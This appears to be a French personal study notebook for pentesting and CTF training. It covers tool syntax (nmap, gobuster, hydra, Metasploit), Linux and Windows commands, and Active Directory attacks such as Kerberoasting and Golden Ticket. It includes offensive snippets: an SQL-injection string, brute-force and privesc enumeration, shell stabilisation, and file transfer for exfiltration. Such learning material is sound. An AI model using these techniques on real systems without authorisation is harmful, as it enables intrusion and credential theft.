# Grimoire Cybersécurité - Abdoulaye

> Mon carnet de référence personnel : commandes, outils, concepts, techniques.
> En sécurité on ne mémorise pas tout, on note tout pour y revenir, surtout quand on est bloqué.
> Ce fichier grandit à chaque room, chaque CTF, chaque galère résolue.

> **📚 Bibliothèque de référence complète : dossier [`grimoire-cyber/`](grimoire-cyber/).**
> En plus de ce carnet, le repo contient un grimoire structuré et professionnel : **31 thèmes**
> (Linux, Windows/AD, réseau, crypto, web, défense/blue team, malware, principes, exploits notables)
> + annexes (MITRE ATT&CK, ports, aide-mémoire Snort) + write-ups de salles, **en français et en anglais**.
> Point d'entrée : [`grimoire-cyber/fr/INDEX.md`](grimoire-cyber/fr/INDEX.md) (ou `en/INDEX.md`).
> **Les deux se complètent :** ce fichier = mon carnet perso (mes galères réelles, angle entretien) ;
> `grimoire-cyber/` = le manuel de référence exhaustif, thème par thème.

---

## Mode d'emploi

- **À quoi ça sert :** retrouver en 10 secondes une commande, une définition ou une technique déjà croisée.
- **Comment je l'utilise :**
  - J'ajoute une entrée DÈS que je croise une commande, un outil ou un concept nouveau.
  - Pour chercher : Ctrl+F (le fichier est en Markdown, lisible partout).
  - Je note avec MES mots, pas du copier-coller que je ne comprends pas.
- **Convention par commande :** ce qu'elle fait, la syntaxe, **un exemple complet copiable**, l'option à retenir.
- **Si tu hésites sur l'ORDRE des options** (où mettre `-sV`, avant ou après le port ?), va directement à **"Comment se construit une commande"**, tout au début de la section 3. La règle y est écrite une fois pour toutes.
- **Les sections "Recettes"** (nmap, tcpdump) contiennent les commandes réelles prêtes à copier, dans l'ordre où on les lance sur une cible. C'est là qu'il faut aller quand on est en pleine session et qu'on n'a pas le temps de réfléchir.

---

## Sommaire (index cliquable)

> **Sur GitHub, y compris sur téléphone :** clique sur un titre ci-dessous, ça te téléporte directement à la fiche. Pour chercher un mot précis (une commande, un concept), utilise le menu du navigateur **"Rechercher dans la page"** sur mobile, ou **Ctrl+F** sur ordinateur.

**Les grandes parties**

1. [Méthodologie](#1-méthodologie-workflow-dun-test-dintrusion)
2. [Outils (tableau récap)](#2-outils)
3. [Commandes et systèmes](#3-commandes-par-outil) — le gros morceau, détaillé juste en dessous
4. [Glossaire](#4-glossaire-concepts--définitions)
5. [Techniques par thème](#5-techniques-par-thème)
6. [Astuces, pièges, à retenir](#6-astuces-pièges-à-retenir)
7. [Liens utiles](#7-liens-utiles)

**Les fiches (partie 3), par thème**

*Bases et systèmes*
- [Comment se construit une commande](#comment-se-construit-une-commande-à-lire-avant-tout-le-reste)
- [Gobuster](#gobuster)
- [Commandes Linux](#commandes-linux-linux-fundamentals-parts-1-à-3)
- [Windows](#windows-windows-fundamentals-1-2-3)
- [Active Directory](#active-directory-ad-basics)
- [Windows / AD : compléments](#windows--active-directory--compléments-débogage-en-conditions-réelles)
- [Ligne de commande (cmd, PowerShell, shell)](#ligne-de-commande--cmd-powershell-shell-linux-command-line-module-4)

*Réseau*
- [Networking / Réseau](#networking--réseau-module-5)
- [Wireshark](#wireshark-analyse-et-déchiffrement-de-trafic)
- [Tcpdump](#tcpdump-capture-réseau-en-ligne-de-commande)
- [Nmap](#nmap-scanner-réseau)

*Cloud et cryptographie*
- [Cloud Security Fundamentals](#cloud-security-fundamentals)
- [Cryptographie (bases)](#cryptographie-cryptography-basics)
- [Cryptographie à clé publique](#cryptographie-à-clé-publique-public-key-cryptography-basics)
- [Hachage](#hachage-hashing-basics)
- [John the Ripper](#john-the-ripper-crackage-de-hash)

*Exploitation (module 7)*
- [Moniker Link (CVE-2024-21413)](#moniker-link-cve-2024-21413)
- [Metasploit](#metasploit-le-framework-dexploitation)

*Web (module 8)*
- [Web : applis, bases de données et outils offensifs](#web--applications-bases-de-données-et-outils-offensifs-module-8)

*Défense (module 10)*
- [Défense : SOC, forensics, réponse à incident, logs](#défense--soc-forensics-réponse-à-incident-logs-module-10)
  - [Intro à la sécurité défensive](#introduction-à-la-sécurité-défensive-intro-to-defensive-security)
  - [SOC Fundamentals](#soc-fundamentals-le-centre-des-opérations-de-sécurité)
  - [Digital Forensics](#digital-forensics-fundamentals-investigation-numérique)
  - [Incident Response](#incident-response-fundamentals-réponse-à-incident)
  - [Logs Fundamentals](#logs-fundamentals-journaux)

*Solutions de sécurité (module 11)*
- [Solutions de sécurité : SIEM, pare-feu, IDS, scan de vulns](#solutions-de-sécurité--siem-pare-feu-ids-scan-de-vulnérabilités-module-11)
  - [Intro to SIEM](#intro-to-siem-security-information-and-event-management)
  - [Firewall Fundamentals](#firewall-fundamentals-pare-feu)
  - [IDS & Snort](#ids-fundamentals--snort-détection-dintrusion)
  - [Vulnerability Scanning](#vulnerability-scanning-scan-de-vulnérabilités)

> Cet index grandit avec le grimoire : à chaque nouvelle fiche, on ajoute sa ligne ici.

---

## 1. Méthodologie (workflow d'un test d'intrusion)

> Les grandes étapes. On les enrichira au fil du parcours.

1. **Reconnaissance** : récolter des infos sur la cible.
2. **Énumération / scan** : identifier services, ports, pages, technologies.
3. **Exploitation** : utiliser une faille pour obtenir un accès.
4. **Post-exploitation** : élévation de privilèges, persistance, mouvement latéral.
5. **Reporting** : documenter tout ce qui a été fait et trouvé.

### Que faire face à... (l'index anti-blocage)

> Le réflexe quand tu es bloqué : trouve ta situation dans ce tableau, il te route vers le bon outil (détaillé plus bas dans le grimoire). Les `(à documenter)` sont les prochaines fiches à ajouter, note-les au fil de tes galères.

| Situation | Réflexe / outil |
|---|---|
| Un serveur web ouvert | `gobuster dir` (répertoires cachés) + `nikto` (vulns) + `curl`/navigateur (lire) + regarder le code source |
| Code HTTP `401` | Authentification requise → `curl -u user:pass`, brute-force `hydra ... http-get` |
| Code HTTP `301` | Redirection → ajouter le `/` final, ou `curl -L` / `gobuster -r` |
| Trouver les AUTRES ports | `nmap -p- -sV IP` (tous les ports + versions) |
| Nom + version d'un service | ligne `Server:` (`curl -I`, Nikto) ou colonne VERSION de `nmap -sV` |
| Un login à forcer | `hydra` : `http-post-form` pour un formulaire, `http-get` pour une pop-up `401` |
| Une injection SQL | à la main (`' OR 1=1 -- -`) ou automatisé (`sqlmap`) |
| Un partage SMB (445) | `smbclient -L //IP/`, `enum4linux IP` *(à documenter)* |
| Un hash à casser | `hashcat` / `john` + `rockyou.txt` |
| Un shell instable (nc) | stabiliser TTY : `python3 -c 'import pty; pty.spawn("/bin/bash")'` |
| J'ai un shell, où est le flag ? | `find / -name "*flag*" 2>/dev/null` puis `cat CHEMIN_COMPLET` (`cat`, pas `type`, sous Linux) |
| Devenir root (privesc Linux) | `sudo -l`, `find / -perm -4000 2>/dev/null` (SUID), puis linpeas *(à documenter)* |
| Un service Tomcat + creds | déployer un `.war` via `exploit/multi/http/tomcat_mgr_upload` |
| Une réponse "juste" est refusée | c'est le FORMAT : espace en trop, casse, décoder l'indice `****` (chaque `*` = 1 caractère) |
| Cible Windows / Active Directory | `nmap`, RDP (`xfreerdp`), Metasploit + Meterpreter, `whoami /priv` |
| Un Event ID Windows à identifier | 4624 (connexion OK), 4625 (échec), 4720 (création compte), 104 (logs effacés), 4688 (processus lancé) → fiche Logs |
| Analyser un access log Apache | `cat`, `grep "IP" access.log`, `less` (`/` cherche, `n` suivant) ; repérer code HTTP + User-Agent → fiche Logs |
| Trier une alerte SOC | matrice des **5 W** (What/When/Where/Who/Why) + croiser avec le planning interne → fiche SOC |
| Écrire une règle Snort | `action proto src port -> dst port (msg;sid;rev;)` dans `local.rules` → fiche IDS/Snort |
| Snort : `Unknown command line alert option: alert_fast` | c'est du Snort 3 dans un env Snort 2 → utilise `-A console` ou `-A full` → fiche Snort en pratique |
| Snort : `0 Snort rules read` | une ligne non-règle sans `#` (ex. `$Id`) casse le fichier → commente-la → fiche Snort en pratique |
| Snort : `Unable to open rules file` | pas dans le bon dossier → `cd` dans le dossier de la tâche (le `.pcap` et `local.rules` doivent être là) |
| Snort : rien ne s'affiche / pas de compte | `-q` masque le résumé → relance SANS `-q`, lis `Alerts: N` |
| Snort : compte qui s'accumule / faux | tu n'as pas vidé le log → `sudo rm -f /var/log/snort/alert` avant chaque run |
| Snort : lire le paquet N d'un pcap | `sudo snort -q -r X.pcap -n N -v \| tail -n 5` (pcap brut, pas le log) → fiche Snort en pratique |
| Snort : détecter un texte (login FTP, code 530/230/331) | règle avec `content:"..."` (deux `content:` = ET) → fiche Snort en pratique |
| Différence `->` et `<>` en Snort | `->` un seul sens (src→dst), `<>` les deux sens → fiche Snort en pratique |
| Extraire des métadonnées | `pdfinfo fichier.pdf` (auteur/date), `exiftool image.jpg` (GPS/appareil) → fiche Forensics |
| Convertir des coordonnées GPS | remplacer `deg` par `°`, enlever les espaces avant de coller dans une carte → fiche Forensics |
| Bloquer un port avec le pare-feu Linux | `sudo ufw deny 22/tcp` (ports Windows Defender : séparés par virgule SANS espace) → fiche Firewall |
| CVE vs CVSS | CVE = identifiant unique (MITRE) ; CVSS = score 0-10 (5.3 = Medium) → fiche Vuln Scanning |

---

## 2. Outils

| Outil | À quoi ça sert | Vu dans |
|---|---|---|
| Gobuster | Découvrir des répertoires/pages/fichiers cachés d'un site web par brute-force | Offensive Security Intro |
| Wireshark | Capturer et analyser le trafic réseau paquet par paquet (fichiers `.pcap` / `.pcapng`) | Networking : Secure Protocols, Wireshark: The Basics |
| Tcpdump | Capturer et filtrer le trafic réseau en **ligne de commande** (bibliothèque libpcap) | Networking : Tcpdump: The Basics |
| nmap | Scanner les ports/services ouverts et découvrir les hôtes d'un réseau | Networking : Nmap: The Basics |
| TShark | Analyser un `.pcap` en **ligne de commande** (Wireshark en CLI) : filtres, extraction de champs | Networking : TShark Challenge |
| John the Ripper | **Cracker des hash** et mots de passe (dictionnaire / brute-force). Jumbo John = version étendue | Cryptography : John the Ripper: The Basics |
| Responder | Capturer des hash d'authentification Windows (netNTLMv2) en répondant aux requêtes LLMNR / NBT-NS / SMB | Exploitation : Moniker Link |
| Metasploit | **Framework d'exploitation** le plus utilisé : trouver et lancer des exploits, gérer payloads, sessions et post-exploitation (via `msfconsole`) | Exploitation : Metasploit |

---

## 3. Commandes par outil

### Comment se construit une commande (à lire avant tout le reste)

> La question qui fait perdre du temps n'est presque jamais "quelle option ?", c'est **"où je la mets ?"**. Voici la règle, une fois pour toutes.

**La forme générale :**

```
commande  [options]  [cible]
```

Exemple lu à voix haute : `nmap -sV 10.10.10.10` = "nmap, avec la détection de version, sur cette machine".

**Les 4 règles qui répondent à 90 % des hésitations**

1. **La cible se met à la FIN.** L'adresse IP, le nom de domaine ou l'URL est le dernier élément. `nmap -sV -p 80 10.10.10.10` et non `nmap 10.10.10.10 -sV -p 80` (qui marche souvent, mais prends l'habitude propre)
2. **L'ordre des options entre elles n'a AUCUNE importance.** `nmap -sS -sV -p-` et `nmap -p- -sV -sS` font exactement la même chose. Tu n'as donc rien à mémoriser là-dessus
3. **Une option qui attend une valeur est TOUJOURS suivie immédiatement de sa valeur.** C'est la seule position vraiment obligatoire :
   - `-p 80` : le 80 appartient au `-p`, on ne peut pas les séparer
   - `-w rapport.pcap` : le nom du fichier appartient au `-w`
   - `-i eth0` : l'interface appartient au `-i`
4. **Les options courtes se collent parfois.** `-sS -sV` peut s'écrire `-sSV`. Pratique, mais écris-les séparées tant que tu apprends, c'est plus lisible quand tu relis ton historique.

**Les deux formes d'options**

| Forme | Exemple | Remarque |
|---|---|---|
| Courte, un tiret | `-p 80` | Une seule lettre |
| Longue, deux tirets | `--top-ports 20` | Un mot entier, plus lisible |

**Le réflexe quand tu ne sais plus** (il vaut mieux que toute mémorisation) :

```
nmap --help
```
```
man nmap
```

Sur Windows, l'équivalent est `nmap /?` ou `Get-Help nmap`.

> **Cas particulier à connaître : `tcpdump`.** Il ne suit pas tout à fait ce modèle. Il prend `[options]` **puis une expression de filtre** en langage naturel, qui va à la fin :
> `sudo tcpdump -i eth0 -w capture.pcap host 10.10.10.10 and port 443`
> Les options d'abord (`-i`, `-w`), le filtre ensuite. Détaillé dans sa section.

---

### Gobuster
Brute-force de répertoires et fichiers cachés sur un serveur web.

**Syntaxe de base (mode répertoires) :**
```
gobuster dir -u <URL_cible> -w <chemin_wordlist>
```

**Exemple :**
```
gobuster dir -u http://10.10.10.10 -w /usr/share/wordlists/dirb/common.txt
```

**Quelle wordlist ? (LA confusion qui bloque, celle qui m'a coincé une fois)**

Il existe DEUX familles de wordlists, à ne JAMAIS mélanger :

| Pour chercher... | Wordlist | Chemin habituel |
|---|---|---|
| **des répertoires / pages web** (gobuster, ffuf) | `directory-list-2.3-medium.txt` ou `common.txt` | `/usr/share/wordlists/dirbuster/` ou `/usr/share/wordlists/dirb/` |
| **des mots de passe** (hydra, john, hashcat) | `rockyou.txt` | `/usr/share/wordlists/rockyou.txt` |

- `rockyou.txt` = **mots de passe**, jamais pour des répertoires. `dirb/rockyou.txt` **n'existe pas** (c'est ce qui fait planter la commande avec `does not exist`).
- Valeur sûre pour les répertoires : `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`.

**Réflexe quand `-w` renvoie `does not exist` :** le fichier n'est pas là où je crois. Je liste ce que j'ai VRAIMENT sur cette machine, puis je colle le bon chemin :
```
ls /usr/share/wordlists/
ls /usr/share/wordlists/dirbuster/
locate directory-list          # sinon : find / -name "directory-list*" 2>/dev/null
```

**Options utiles :**
- `dir` : mode découverte de répertoires/fichiers (autres modes : `dns`, `vhost`)
- `-u` : l'URL de la cible, entre guillemets : `"http://IP"`
- `-w` : la wordlist (voir le tableau ci-dessus)
- `-x php,txt,html` : tester aussi ces extensions
- `-t 50` : threads (plus rapide)
- `-r` : **suivre les redirections**. Sans lui, une page qui redirige s'affiche `(Status: 301)` ; avec lui, Gobuster va au bout et montre le vrai code (souvent `200`). **Optionnel**, il ne casse rien
- `-b 404,403` : masquer ces codes pour réduire le bruit

**Commande fiable à copier :**
```
gobuster dir -u "http://IP_CIBLE" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50
```

**Lire la sortie :**
```
/guidelines    (Status: 200)   -> existe et accessible
/protected     (Status: 401)   -> existe mais demande un login (piste !)
/server-status (Status: 403)   -> existe mais accès interdit
```
Un `401` ou un `403` n'est PAS un échec : il **confirme que le répertoire existe**, il est juste protégé. C'est souvent la piste la plus intéressante à creuser.

**Attention (erreur classique) :** Gobuster ne casse PAS de mots de passe, il découvre du contenu web caché. Pour les mots de passe : Hydra (en ligne), John/Hashcat (hors ligne), et là oui, avec `rockyou.txt`.

---

### Commandes Linux (Linux Fundamentals Parts 1 à 3)

> Les commandes pour se repérer et lire dans un système Linux depuis le terminal.
> Rappel de lecture : une commande se lit `commande [options] [cible]`.

| Commande | Ce qu'elle fait | Exemples utiles |
|---|---|---|
| `echo` | Affiche le texte qu'on lui donne | `echo Bonjour` affiche `Bonjour` |
| `whoami` | Affiche le nom de l'utilisateur connecté | `whoami` |
| `pwd` | *Print Working Directory* : affiche le dossier où tu te trouves | `pwd` donne par ex. `/home/user` |
| `ls` | Liste le contenu (fichiers et dossiers) du dossier | `ls` ; `ls -l` (détails) ; `ls -a` (montre les fichiers cachés) |
| `cd` | *Change Directory* : se déplacer d'un dossier à un autre | `cd Documents` ; `cd ..` (remonte) ; `cd ~` (dossier perso) ; `cd /` (racine) |
| `cat` | Affiche le contenu d'un fichier texte | `cat notes.txt` |

**À retenir :**
- **Terminal / shell :** l'interface en texte où tu tapes des commandes. Le shell (souvent Bash) est le programme qui les interprète. Pas de magie, juste une conversation avec la machine.
- **Chemin absolu vs relatif :** un chemin qui commence par `/` part de la racine (ex : `/home/user/notes.txt`, c'est l'adresse complète). Sinon, il part d'où tu es (ex : `notes.txt`).
- `ls -a` révèle les fichiers cachés (nom qui commence par un `.`). Réflexe utile en pentest pour ne rien rater.

**Recherche de fichiers et de texte :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `find` | Cherche des fichiers/dossiers par nom, type, taille | `find /home -name "*.txt"` |
| `grep` | Cherche du TEXTE à l'intérieur d'un fichier | `grep "THM" access.log` |
| `*` (wildcard) | Remplace n'importe quelle suite de caractères | `ls *.log` |

> En cyber : `find / -perm -4000 2>/dev/null` liste les binaires SUID (piste classique d'élévation de privilèges). `grep -R "password" /etc` fouille des fichiers à la recherche de mots de passe.

**Opérateurs et redirections du shell :**

| Opérateur | Rôle | Exemple |
|---|---|---|
| `&&` | Enchaîne : la 2e commande ne part que si la 1re a réussi | `cd /tmp && ls` |
| `&` | Lance la commande en arrière-plan | `./scan.sh &` |
| `>` | Redirige la sortie vers un fichier (ÉCRASE le contenu) | `echo salut > note.txt` |
| `>>` | Redirige la sortie vers un fichier (AJOUTE à la fin) | `echo suite >> note.txt` |

Le **pipe** `|` envoie la sortie d'une commande dans une autre : `cat access.log | grep THM`.

**Créer, copier, déplacer, supprimer :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `touch` | Crée un fichier vide | `touch note.txt` |
| `mkdir` | Crée un dossier | `mkdir outils` |
| `cp` | Copie un fichier | `cp note.txt copie.txt` |
| `mv` | Déplace OU renomme | `mv note.txt /tmp/` ; `mv a.txt b.txt` (renomme) |
| `rm` | Supprime (`-R` pour un dossier entier) | `rm note.txt` ; `rm -R dossier` |
| `file` | Dit de quel TYPE est un fichier | `file image.jpg` |

**Se connecter et transférer à distance :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `ssh` | Se connecter à une machine distante (chiffré) | `ssh user@10.10.10.10` |
| `scp` | Copier un fichier via SSH entre deux machines | `scp fichier user@ip:/tmp/` |
| `wget` | Télécharger un fichier depuis le web | `wget http://ip:8000/.flag.txt` |
| `curl` | LIRE le contenu d'une page ou d'un endpoint web dans le terminal | `curl http://IP/guidelines` |
| `python3 -m http.server` | Lancer un mini serveur web pour partager des fichiers | `python3 -m http.server 8000` |

> En cyber : `ssh` sert au mouvement latéral ; `wget` + `python3 -m http.server` servent à transférer ses outils sur la cible ou à exfiltrer des fichiers.
> **`wget` vs `curl` (à ne pas confondre) :** `wget URL` **télécharge** un fichier (puis `cat` pour le lire) ; **`curl URL` AFFICHE** directement le contenu dans le terminal. Pour lire un répertoire trouvé par Gobuster (ex : y trouver un nom, un texte, une réponse d'API), c'est **`curl http://IP/chemin`** ou le navigateur. Options utiles : `curl -s` (silencieux), `curl -I` (juste les en-têtes), `curl -L` (suivre les redirections).
> **Piège du `301 Moved Permanently` :** si `curl` d'un répertoire renvoie un `301` vers la même adresse avec un `/` final, c'est qu'il manque le slash (Apache redirige les répertoires vers leur version avec `/`). Solution : ajoute le slash (`curl http://IP/dossier/`) ou laisse `-L` suivre. Même logique que le `-r` de Gobuster.

**Utilisateurs et permissions :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `whoami` | Affiche l'utilisateur courant | `whoami` |
| `su` | Change d'utilisateur | `su root` |
| `sudo` | Exécute une commande en tant qu'admin (root) | `sudo apt update` |

> En cyber : le but d'un privesc, c'est de passer d'un utilisateur normal à `root`. `sudo -l` liste ce qu'on a le droit de lancer en sudo : réflexe d'énumération systématique.

**Processus (ce qui tourne sur la machine) :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `ps` | Liste les processus de TA session | `ps` |
| `ps aux` | Liste TOUS les processus du système, avec détails | `ps aux` |
| `top` | Vue TEMPS RÉEL des processus (CPU, mémoire) | `top` (quitter avec `q`) |
| `kill` | Arrête un processus via son PID | `kill 1337` |

> **PID** = *Process ID*, le numéro unique de chaque processus.
> **En cyber (important) :** `ps aux` révèle les processus tournant en `root` (cibles de privesc) et parfois des mots de passe passés en argument de commande (visibles de tous). `top` sert à repérer un processus anormal (cryptomineur, reverse shell qui consomme le CPU). Côté blue team, c'est comme ça qu'on détecte une activité malveillante.
> **Namespaces (espaces de noms) :** mécanisme qui ISOLE les processus entre eux (chacun croit être seul sur la machine). C'est la base des conteneurs (Docker). En pentest, "s'évader" d'un conteneur mal isolé est une technique connue.

**Services et maintenance :**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `systemctl` | Gérer les services (démarrer, arrêter, statut) | `systemctl status ssh` |
| `apt` | Gérer les paquets (installer des programmes) | `sudo apt install nmap` |
| `crontab -e` | Planifier des tâches automatiques (cron) | (édite les tâches planifiées) |

> En cyber : les tâches `cron` mal configurées sont une voie classique de privesc et de persistance. Les journaux vivent dans `/var/log` (la défense les analyse, l'attaquant cherche à les effacer).

**Éditer du texte dans le terminal :**

| Outil | À retenir |
|---|---|
| `nano` | Simple, idéal débutant. Sauver : `Ctrl+O`, quitter : `Ctrl+X` |
| `vim` | Puissant mais austère. Quitter sans sauver : `Échap` puis `:q!` |

**Aide et raccourcis vitaux :**

| Raccourci / commande | Rôle |
|---|---|
| `man <commande>` | Le manuel complet d'une commande (ex : `man ls`) |
| `<commande> --help` | Aide rapide |
| `Tab` | Autocomplétion des noms de fichiers/commandes |
| `Ctrl + C` | Annuler / interrompre la commande en cours |
| `Ctrl + L` | Nettoyer l'écran (ou `clear`) |
| Flèche haut | Rappeler la commande précédente |

**Répertoires importants à connaître :**

| Dossier | Contenu |
|---|---|
| `/etc` | Configurations système (dont `/etc/passwd` et `/etc/shadow` pour les comptes) |
| `/home` | Dossiers personnels des utilisateurs |
| `/root` | Dossier personnel de l'administrateur root |
| `/tmp` | Fichiers temporaires (souvent inscriptible par tous, utile en pentest) |
| `/var/log` | Les journaux (logs) du système |

### Windows (Windows Fundamentals 1-2-3)

**Le bureau (GUI) et ses éléments :**

| Élément | Rôle |
|---|---|
| Desktop | Le bureau, l'écran d'accueil |
| Taskbar (barre des tâches) | La barre du bas, avec les programmes ouverts/épinglés |
| Start Menu (menu Démarrer) | Le bouton Windows, accès aux programmes et paramètres |
| Search Box (Cortana) | La barre de recherche |
| Task View | Vue de toutes les fenêtres et des bureaux virtuels |
| Notification Area (System Tray) | Zone en bas à droite : horloge, réseau, son |
| Action Center | Le centre de notifications (la bulle tout à droite) |

**Système de fichiers et dossiers clés :**

| Élément | Rôle |
|---|---|
| NTFS | Le système de fichiers moderne de Windows (gère permissions, chiffrement, journalisation) |
| `C:\Windows\System32` | Le cœur du système : exécutables et DLL critiques de Windows |
| `C:\Users` | Les dossiers personnels des utilisateurs |
| `C:\Program Files` | Les logiciels installés |

> En cyber : NTFS gère les permissions (onglet "Security" des propriétés d'un fichier). `System32` est une planque classique de malwares.

**Comptes utilisateurs :**

| Compte | Rôle |
|---|---|
| Administrator | Compte admin intégré, tout-puissant |
| Guest | Compte invité, désactivé par défaut (bonne pratique) |
| DefaultAccount / WDAGUtilityAccount | Comptes système intégrés |
| Compte standard | Utilisateur normal, droits limités |

Outil : `lusrmgr.msc` (Local Users and Groups) pour gérer les comptes locaux. Astuce : le mot de passe d'un compte est parfois caché dans sa **Description**.

**Outils système à connaître** (à taper dans Exécuter `Win + R`, ou la recherche) :

| Commande | Ce que ça ouvre |
|---|---|
| `cmd` | Invite de commandes (Command Prompt) |
| `powershell` | PowerShell (shell bien plus puissant) |
| `lusrmgr.msc` | Utilisateurs et groupes locaux |
| `services.msc` | Les services Windows (démarrer/arrêter) |
| `msconfig` | Configuration système (démarrage, services) |
| `msinfo32` | Informations système |
| `regedit` | Éditeur du Registre |
| `resmon` | Moniteur de ressources |
| `taskmgr` | Gestionnaire des tâches (processus, perf) |
| `control` | Panneau de configuration |
| `compmgmt.msc` | Gestion de l'ordinateur |

> En cyber : le **Registre** (`regedit`) est une mine d'or et une planque de persistance (clés de démarrage automatique). `services.msc` et `taskmgr` servent à repérer un service/processus malveillant. `msconfig` montre ce qui se lance au démarrage.

**Sécurité Windows :**

| Élément | Rôle |
|---|---|
| Windows Defender | L'antivirus intégré |
| Windows Firewall | Le pare-feu (filtre le trafic réseau) |
| BitLocker | Chiffrement du disque |
| Windows Update | Les mises à jour de sécurité |
| UAC | Contrôle de compte (autorisation admin avant un changement système) |

**Commandes cmd de base (l'équivalent Windows du terminal Linux) :**

| Windows (cmd) | Équivalent Linux | Rôle | Exemple complet |
|---|---|---|---|
| `dir` | `ls` | Lister le contenu d'un dossier | `dir C:\Users` |
| `dir /a` | `ls -a` | Lister **y compris** les fichiers cachés | `dir /a C:\Users\Public` |
| `dir /s` | `find` | Chercher récursivement dans les sous-dossiers | `dir /s /b C:\*.txt` |
| `cd` | `cd` | Changer de dossier | `cd C:\Windows\System32` |
| `type` | `cat` | Afficher le contenu d'un fichier | `type C:\Users\phillip\notes.txt` |
| `cls` | `clear` | Nettoyer l'écran | `cls` |
| `ipconfig` | `ip a` | Configuration réseau | `ipconfig` |
| `ipconfig /all` | `ip a` détaillé | Config complète (MAC, DNS, DHCP) | `ipconfig /all` |
| `whoami` | `whoami` | Utilisateur courant | `whoami` |
| `whoami /priv` | - | Privilèges du compte courant | `whoami /priv` |
| `net user` | (gestion users) | Lister les comptes locaux | `net user` |
| `net user <nom>` | `id <nom>` | Détails d'un compte précis | `net user phillip` |
| `net localgroup` | `groups` | Lister les groupes locaux | `net localgroup administrators` |
| `systeminfo` | `uname -a` | Infos système (OS, build, correctifs) | `systeminfo` |

> En cyber : les 4 premières commandes lancées sur une cible Windows fraîchement compromise sont **toujours** les mêmes :
> ```
> whoami /priv
> ```
> ```
> net user
> ```
> ```
> ipconfig /all
> ```
> ```
> systeminfo
> ```
> Qui suis-je, quels sont mes droits, qui d'autre existe sur cette machine, où suis-je sur le réseau, et quelle version tourne. Dans cet ordre.

### Active Directory (AD Basics)

**Concepts fondamentaux :**

| Terme | Définition |
|---|---|
| Active Directory (AD) | L'annuaire qui centralise la gestion des utilisateurs, ordinateurs et ressources d'un réseau Windows d'entreprise |
| Domaine (Domain) | Un regroupement logique d'objets (utilisateurs, machines) gérés ensemble. Ex : le domaine `THM` |
| Contrôleur de domaine (Domain Controller, DC) | Le serveur qui héberge l'AD et authentifie tout le monde. Le cerveau du domaine |
| AD DS (AD Domain Services) | Le rôle Windows qui fait tourner l'Active Directory |

**Objets de l'AD :**

| Objet | Rôle |
|---|---|
| Utilisateurs (Users) | Les comptes des personnes (ex : `THM\phillip`) |
| Ordinateurs (Computers) | Les machines jointes au domaine |
| Groupes (Groups) | Regroupent des utilisateurs pour donner des droits en bloc |
| Unités d'organisation (OU) | Des "dossiers" pour organiser et gérer les objets (par service, par site) |
| GPO (Group Policy Object) | Stratégies de groupe : règles appliquées automatiquement (mots de passe, restrictions, config) |

**Compte de domaine vs compte local :**
- Compte **local** : existe sur UNE seule machine (ex : l'Administrator local).
- Compte de **domaine** : géré par l'AD, utilisable sur toutes les machines du domaine.
- Format de connexion : `DOMAINE\utilisateur` (ex : `THM\phillip`) pour préciser un compte du domaine.

**Types de groupes :**
- **Groupes de sécurité** : donnent des permissions et des accès.
- **Groupes de distribution** : servent aux listes de diffusion (email), pas aux permissions.

**Délégation :** un admin peut déléguer un droit précis (ex : autoriser `phillip` à réinitialiser le mot de passe de `sophie`) sans donner les pleins pouvoirs. C'est exactement l'exercice que tu as fait.

**Authentification dans le domaine (Kerberos et NTLM) :**

C'est la partie la plus importante côté sécurité. Deux protocoles :

- **Kerberos** (le protocole moderne, utilisé par défaut) : fonctionne avec des **tickets** pour prouver ton identité sans renvoyer ton mot de passe à chaque fois.
  - **KDC (Key Distribution Center)** : le service, situé sur le DC, qui distribue les tickets.
  - **TGT (Ticket Granting Ticket)** : le "ticket maître". À la connexion, le DC te le remet après avoir vérifié ton mot de passe. Il prouve que tu es authentifié.
  - **TGS (Ticket Granting Service / Service Ticket)** : pour accéder à un service précis (partage de fichiers, serveur), tu présentes ton TGT au KDC, qui te délivre un TGS pour CE service.
  - Image mentale : le **TGT** = ta carte d'accès validée à l'entrée du bâtiment ; le **TGS** = le badge qui ouvre une salle précise.
- **NTLM (NT LAN Manager)** : l'ancien protocole (challenge-réponse basé sur le hash du mot de passe). Moins sûr, mais encore présent pour la compatibilité.

> **En cyber (ultra important pour l'OSCP) :** Kerberos et ses tickets sont au cœur des attaques AD les plus connues :
> - **Kerberoasting** : réclamer des TGS de comptes de service, puis cracker leur mot de passe hors ligne.
> - **Pass-the-Ticket** : voler un TGT/TGS pour usurper une identité.
> - **Golden Ticket** : forger un TGT avec la clé du compte `krbtgt` = contrôle total du domaine.
> Côté NTLM : **Pass-the-Hash** (rejouer le hash sans connaître le mot de passe). Tu approfondiras tout ça en Phase 2/3.

**Arbres, forêts et relations d'approbation (Trees, Forests, Trusts) :**

- **Arbre (Tree)** : plusieurs domaines qui partagent le même nom de base (ex : `thm.local`, `sales.thm.local`).
- **Forêt (Forest)** : un regroupement de plusieurs arbres. Le plus haut niveau d'organisation d'un AD.
- **Relation d'approbation (Trust)** : un lien entre deux domaines qui permet aux utilisateurs de l'un d'accéder aux ressources de l'autre. Uni- ou bidirectionnel.

> En cyber : les trusts entre domaines sont exploités pour se déplacer d'un domaine à l'autre, souvent pour remonter vers le domaine racine de la forêt (le contrôle ultime).

> **En cyber (crucial pour l'OSCP) :** l'Active Directory est LA cible n°1 en entreprise. Compromettre le **Contrôleur de domaine (DC)**, c'est prendre le contrôle de tout le réseau, le jackpot. Une grande partie du pentest interne et de l'OSCP tourne autour de l'AD : énumérer les utilisateurs et groupes, abuser des GPO, élever ses privilèges dans le domaine, se déplacer de machine en machine (mouvement latéral). Le format `DOMAINE\user`, les OU, les groupes, la délégation : tout ce que tu viens de voir est le socle de l'attaque d'un AD.

---

### Windows / Active Directory : compléments (débogage en conditions réelles)

> Complète les sections Windows et AD ci-dessus, avec ce qui a été appris en déboguant de vraies galères (le 12/07).

**Commandes système en plus :**

| Commande | Ce qu'elle fait |
|---|---|
| `ver` | Version complète de Windows (Majeur.Mineur.Build.**Révision**). C'est `ver` qui donne la révision, pas `systeminfo` |
| `driverquery` | Liste les pilotes installés |
